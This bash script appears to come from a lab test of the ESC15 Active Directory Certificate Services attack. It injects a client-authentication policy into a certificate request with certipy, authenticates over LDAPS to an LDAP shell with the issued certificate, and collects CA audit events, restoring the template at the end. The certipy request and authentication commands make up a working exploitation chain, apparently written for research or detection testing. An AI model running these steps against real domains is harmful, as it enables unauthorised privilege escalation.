#!/usr/bin/env bash
# 4bc/37b-esc15.sh - row 37 stage A2/B2: clear the template Application Policy
# list (the wave 2A shape was back), re-run the attribute path end to end,
# re-run the raw CSR with the CertificateTemplate attribute, then restore the
# template list to Server Authentication.
set -uo pipefail
cd "$(dirname "$0")"
source ./lib.sh
OUT="$EVID/37-esc15"; mkdir -p "$OUT"
guard_branch esc-full "$DC01_NAME"

log "clear msPKI-Certificate-Application-Policy on ESC15-V1ESS"
gc "$DC01_NAME" 120000 -Command "
\$config=(Get-ADRootDSE).ConfigurationNamingContext
\$dn=\"CN=ESC15-V1ESS,CN=Certificate Templates,CN=Public Key Services,CN=Services,\$config\"
Set-ADObject \$dn -Clear 'msPKI-Certificate-Application-Policy'
'appPolicy_after_clear=' + ((Get-ADObject \$dn -Properties msPKI-Certificate-Application-Policy).'msPKI-Certificate-Application-Policy' -join ',')
'nameFlag=' + (Get-ADObject \$dn -Properties msPKI-Certificate-Name-Flag).'msPKI-Certificate-Name-Flag'
" | tee "$OUT/template-cleared.txt" | tail -3

log "attribute path again"
kali "cd /tmp/r3/4bc && rm -f e15b*; timeout 150 certipy req -u alice@lab.local -p 'P@ssw0rd-alice' -ca LAB-CA01-CA -dc-ip 10.0.0.10 -ns 10.0.0.10 -target 10.0.0.11 -template ESC15-V1ESS -application-policies 1.3.6.1.5.5.7.3.2 -out e15b > e15b-req.txt 2>&1; echo RC=\$? >> e15b-req.txt; grep -a 'Request ID\|Got certificate' e15b-req.txt; certipy cert -pfx e15b.pfx -nokey -out e15b.pem >/dev/null 2>&1; openssl x509 -in e15b.pem -text -noout > e15b-cert.txt 2>&1; grep -aA2 'Application Policies' e15b-cert.txt | head -6"
pull_kali_dir /tmp/r3/4bc "$OUT/kali" >/dev/null 2>&1

log "LDAPS with e15b.pfx at SCBE=2, three CMMs"
run_bind() {
  local cmm="$1" lbl="$2"
  set_dc 2 "$cmm" "37b-$lbl" >/dev/null 2>&1
  kali "cd /tmp/r3/4bc && rm -f e15.ccache; printf 'whoami\n' | KRB5CCNAME=/tmp/r3/4bc/e15.ccache timeout 120 certipy auth -pfx e15b.pfx -dc-ip 10.0.0.10 -ns 10.0.0.10 -ldap-shell > bindb-$lbl.txt 2>&1; echo RC=\$? >> bindb-$lbl.txt"
  pull_kali_dir /tmp/r3/4bc "$OUT/kali" >/dev/null 2>&1
  printf '%-10s %s\n' "$lbl" "$(grep -aE 'Authenticated to|did not return an identity|error|Error|RC=' "$OUT/kali/bindb-$lbl.txt" | tr '\n' ' ' | cut -c1-130)"
}
run_bind 0x18 cmm18
run_bind 0x4 cmm4
run_bind 0x1F cmm1f
set_dc 2 0x18 "37b-restore" >/dev/null 2>&1

log "4886 for the successful attribute-path request (Request from e15b)"
gc "$CA01_NAME" 150000 -Command "
\$s=(Get-Date).AddMinutes(-20); \$e=(Get-Date).AddMinutes(1)
\$out='C:\lab\export\4bc-ca-esc15b.xml'
'<events>' | Set-Content \$out -Encoding UTF8
\$ev=@(Get-WinEvent -FilterHashtable @{LogName='Security';Id=4886;StartTime=\$s;EndTime=\$e} -ErrorAction Stop)
foreach(\$x in \$ev){ \$x.ToXml() | Add-Content \$out -Encoding UTF8 }
'</events>' | Add-Content \$out -Encoding UTF8
'count=' + \$ev.Count
foreach(\$x in \$ev){ \$x.Properties[0].Value.ToString() + ' ' + \$x.Properties[3].Value.ToString() + ' ' + ((\$x.Properties[5].Value -replace \"\`n\",' / ') -as [string]) }
" 2>&1 | tee "$OUT/ca-4886-list.txt" | tail -8
pull "$CA01_NAME" 'C:\lab\export\4bc-ca-esc15b.xml' "$OUT/ca-events-esc15b.xml"

log "raw CSR, CertificateTemplate attribute, ESS off then on"
gc "$DC01_NAME" 120000 -Command "& 'C:\lab\W3F-02-dc01-esc15-nameflag.ps1' -Action noess" | tee "$OUT/nameflag-noess2.txt" | tail -2
gc "$DC01_NAME" 200000 -Command "certreq -submit -f -config 'CA01.lab.local\LAB-CA01-CA' -attrib 'CertificateTemplate:ESC15-V1ESS' 'C:\lab\e15raw.der' 'C:\lab\e15noess.cer'; 'CERTREQ_RC=' + \$LASTEXITCODE" | tee "$OUT/rawcsr-noess2.txt" | tail -8
gc "$DC01_NAME" 120000 -Command "& 'C:\lab\W3F-02-dc01-esc15-nameflag.ps1' -Action ess" | tee "$OUT/nameflag-ess2.txt" | tail -2
gc "$DC01_NAME" 200000 -Command "certreq -submit -f -config 'CA01.lab.local\LAB-CA01-CA' -attrib 'CertificateTemplate:ESC15-V1ESS' 'C:\lab\e15raw.der' 'C:\lab\e15ess.cer'; 'CERTREQ_RC=' + \$LASTEXITCODE; if (Test-Path 'C:\lab\e15ess.cer') { certutil -dump 'C:\lab\e15ess.cer' | Select-String -Pattern 'Application Policies|1.3.6.1.5.5.7.3.2|Request ID' | ForEach-Object { \$_.Line } }" | tee "$OUT/rawcsr-ess2.txt" | tail -12

log "restore template Application Policy list to Server Authentication"
gc "$DC01_NAME" 120000 -Command "
\$config=(Get-ADRootDSE).ConfigurationNamingContext
\$dn=\"CN=ESC15-V1ESS,CN=Certificate Templates,CN=Public Key Services,CN=Services,\$config\"
Set-ADObject \$dn -Replace @{'msPKI-Certificate-Application-Policy'=@('1.3.6.1.5.5.7.3.1')}
'appPolicy_restored=' + ((Get-ADObject \$dn -Properties msPKI-Certificate-Application-Policy).'msPKI-Certificate-Application-Policy' -join ',')
" | tee "$OUT/template-restored.txt" | tail -2
log "ROW37B_DONE"
